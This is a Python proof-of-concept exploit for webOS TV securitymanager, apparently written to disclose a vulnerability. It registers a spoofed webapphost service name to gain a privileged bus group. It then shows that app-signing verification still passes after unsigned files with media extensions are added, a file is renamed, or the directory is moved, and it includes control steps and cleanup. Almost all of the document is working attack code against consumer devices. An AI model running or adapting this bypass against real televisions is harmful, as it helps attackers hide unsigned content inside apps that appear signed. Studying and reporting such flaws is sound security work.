#!/usr/bin/env python3
"""An app adds unsigned files to a signed app directory and verifyAppSigning still returns true.

Run this on the television with /usr/bin/python3.10 (or the python3 of the
device), as any user. If you run it as root, every bus call and every file
operation comes from a forked child that first drops to --uid/--gid (default
505, the uid of the web application runtime). Only --verify uses root.

securitymanager (com.webos.service.sm) signs and verifies app directories.
The digest behind appsigning.sig covers only the CONTENTS of files whose
extension passes _SM_APPSIGNING_CheckFile. Files that end in .png, .gif, .tif,
.jpg, .wav, .avi, .mp4 or .mp3 are not read at all. File names, sizes, count,
order and the directory path are not part of the digest.

The child registers as com.webos.app.webapphost-<nonce>. That name holds the
compat "private" group, which signApp and verifyAppSigning provide. Then:

  0 control  an ungranted name must be refused by the hub.
  1 stage    the app makes a directory with one covered file, index.js.
  2 oracle   verifyAppSigning without a signature must be refused (ERR.401).
  3 sign     signApp writes appsigning.sig over the directory.
  4 baseline verifyAppSigning must return true.
  5 controls a changed index.js and an added extra.js must each be refused.
  6 attack   the app adds a 4096-byte payload file for each excluded
             extension, one at a time, and calls verifyAppSigning after each.
  7 names    the app renames index.js to main.js, then moves the whole
             directory to a new path, and calls verifyAppSigning after each.

PASS means: the controls are refused, and verifyAppSigning returns true for
the directory that carries every payload file, after the rename and after
the move.

--verify (as root) adds the signature-identity comparison: it reads
appsigning.sig, has the app call signApp again on the directory that now
holds the payload files, and reads the signature again. The bytes are
identical. Then the app adds a covered .js file and signs again, and the
signature changes.

Everything is created under --workdir (default /tmp/smdigest-<nonce>) and is
removed at the end.
"""

import argparse
import hashlib
import json
import os
import random
import shutil
import sys

SM = "com.webos.service.sm"
SIGN_URI = "luna://%s/signApp" % SM
VERIFY_URI = "luna://%s/verifyAppSigning" % SM
SIG = "appsigning.sig"
EXCLUDED = ("png", "gif", "tif", "jpg", "wav", "avi", "mp4", "mp3")

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. The hub finds the role of the caller from
# /proc/<pid>/exe. The shipped role of /usr/bin/python3.10 is
# "type": "regular", so the hub applies the normal access-control groups.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=15):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it does anything. This clears all capabilities. The result
    records the uid and CapEff of the child, so the output shows the drop.
    """
    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def compact(text):
    return "".join((text or "(no reply)").split())


def accepted(reply):
    return '"returnValue":true' in compact(reply)


def write(path, data):
    with open(path, "wb") as fh:
        fh.write(data)


def sig_digest(path):
    try:
        with open(os.path.join(path, SIG), "rb") as fh:
            return hashlib.sha256(fh.read()).hexdigest()
    except OSError as exc:
        return "unreadable: %s" % exc


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.app.webapphost-poc" + nonce,
                    help="service name with the compat private group (default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--workdir", default="/tmp/smdigest-" + nonce,
                    help="scratch directory, created and removed (default: %(default)s)")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the app steps when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the app steps when run as root (default 505)")
    ap.add_argument("--verify", action="store_true",
                    help="as root: compare appsigning.sig bytes before and after a re-sign")
    ap.add_argument("--keep", action="store_true", help="do not remove --workdir at the end")
    args = ap.parse_args()

    if args.verify and os.getuid() != 0:
        ap.error("--verify reads the 0400 root-owned appsigning.sig and needs root")

    app = os.path.join(args.workdir, "app")
    moved = os.path.join(args.workdir, "moved-app")

    def control():
        return Bus(args.control_name).call(VERIFY_URI, json.dumps({"appDirPath": app}))

    ctl = run_as(args.uid, args.gid, control)
    print("0 control  uid=%s CapEff=%s name=%s" % (ctl.get("uid"), ctl.get("capeff"),
                                                   args.control_name))
    print("           reply: %s" % compact(ctl.get("result", ctl.get("error"))))
    if HUB_DENIAL not in (ctl.get("result") or ""):
        print("INCONCLUSIVE: the hub did not refuse the control name.")
        return 2

    def attack():
        os.makedirs(app, 0o755)
        write(os.path.join(app, "index.js"), b"var app = 1;\n")
        bus = Bus(args.name)

        def verify(d):
            return compact(bus.call(VERIFY_URI, json.dumps({"appDirPath": d})))

        out = {"steps": []}

        def step(label, reply, want):
            out["steps"].append({"label": label, "reply": reply, "want": want,
                                 "ok": accepted(reply) == (want == "accept")})

        step("2 oracle   no appsigning.sig yet", verify(app), "refuse")
        step("3 sign     signApp on the directory",
             compact(bus.call(SIGN_URI, json.dumps({"appDirPath": app}))), "accept")
        st = os.stat(os.path.join(app, SIG))
        out["sig_stat"] = {"uid": st.st_uid, "mode": oct(st.st_mode & 0o7777), "size": st.st_size}
        step("4 baseline signed directory", verify(app), "accept")
        write(os.path.join(app, "index.js"), b"var app = 2;\n")
        step("5 control  index.js changed", verify(app), "refuse")
        write(os.path.join(app, "index.js"), b"var app = 1;\n")
        step("5 control  index.js restored", verify(app), "accept")
        write(os.path.join(app, "extra.js"), b"var extra = 1;\n")
        step("5 control  extra.js added", verify(app), "refuse")
        os.unlink(os.path.join(app, "extra.js"))
        for ext in EXCLUDED:
            write(os.path.join(app, "payload." + ext), os.urandom(4096))
            step("6 attack   + payload.%-3s (4096 unsigned bytes)" % ext, verify(app), "accept")
        os.rename(os.path.join(app, "index.js"), os.path.join(app, "main.js"))
        step("7 names    index.js renamed to main.js", verify(app), "accept")
        os.rename(app, moved)
        step("7 names    directory moved to %s" % moved, verify(moved), "accept")
        out["listing"] = sorted("%s %d" % (f, os.path.getsize(os.path.join(moved, f)))
                                for f in os.listdir(moved))
        return out

    res = run_as(args.uid, args.gid, attack)
    print("  app      uid=%s CapEff=%s name=%s" % (res.get("uid"), res.get("capeff"), args.name))
    out = res.get("result")
    rc = 1
    if out is None:
        print("ERROR: %s" % res.get("error"))
    else:
        print("1 stage    %s/index.js" % app)
        for s in out["steps"]:
            print("%-52s %-8s %s%s" % (s["label"], "ACCEPTED" if accepted(s["reply"]) else "refused",
                                       s["reply"], "" if s["ok"] else "   <-- UNEXPECTED"))
        print("  %s written by signApp: %s" % (SIG, out["sig_stat"]))
        print("  final directory: %s" % ", ".join(out["listing"]))
        if all(s["ok"] for s in out["steps"]):
            print("PASS: verifyAppSigning accepts a directory with %d unsigned payload files "
                  "(%d bytes), after a rename and after a move; it refuses a changed or added "
                  ".js file." % (len(EXCLUDED), 4096 * len(EXCLUDED)))
            rc = 0
        else:
            print("FAIL: at least one step did not give the expected answer.")

    if args.verify and out is not None and os.path.isdir(moved):
        before = sig_digest(moved)
        resign = run_as(args.uid, args.gid, lambda: compact(
            Bus(args.name).call(SIGN_URI, json.dumps({"appDirPath": moved}))))
        after = sig_digest(moved)
        print("verify     sha256(%s) before re-sign: %s" % (SIG, before))
        print("           signApp on %s -> %s" % (moved, resign.get("result", resign.get("error"))))
        print("           sha256(%s) after  re-sign: %s  %s" % (
            SIG, after, "IDENTICAL: the payload files, the rename and the move are not signed"
            if before == after else "CHANGED"))

        def add_js():
            write(os.path.join(moved, "extra.js"), b"var extra = 1;\n")
            return compact(Bus(args.name).call(SIGN_URI, json.dumps({"appDirPath": moved})))

        resign2 = run_as(args.uid, args.gid, add_js)
        after2 = sig_digest(moved)
        print("           + extra.js, signApp -> %s" % resign2.get("result", resign2.get("error")))
        print("           sha256(%s) after .js:      %s  %s" % (
            SIG, after2, "CHANGED: a covered file is signed" if after2 != after else "IDENTICAL"))
        if before != after or after2 == after:
            rc = 1

    if not args.keep:
        run_as(args.uid, args.gid, lambda: shutil.rmtree(args.workdir, ignore_errors=True))
        if os.getuid() == 0:
            shutil.rmtree(args.workdir, ignore_errors=True)
        print("cleanup    %s removed: %s" % (args.workdir, not os.path.exists(args.workdir)))
    return rc


if __name__ == "__main__":
    sys.exit(main())
